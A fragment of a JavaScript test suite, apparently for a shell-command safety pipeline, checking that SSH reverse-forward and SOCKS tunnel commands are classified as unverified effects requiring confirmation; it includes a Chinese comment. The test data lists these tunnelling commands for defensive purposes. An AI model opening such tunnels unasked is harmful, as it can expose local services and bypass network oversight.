    assert.deepEqual(analysis.operations.filter((entry) => entry.action === 'delete'), [], text)
    assert.equal(decision.kind, 'allow', text)
  }
  // 确实保持确认的隧道事实经管道保持其分级。
  for (const text of ['ssh -R 8080:localhost:3082 host', 'ssh -D 1080 host']) {
    const { analysis, decision } = await evaluatePipeline(text)
    assert.deepEqual(analysis.candidates.map((entry) => entry.kind), ['unverified-effect'], text)
    assert.equal(decision.kind, 'confirm', text)
    assert.equal(decision.ruleId, 'execution.unverified-effect', text)
  }
})
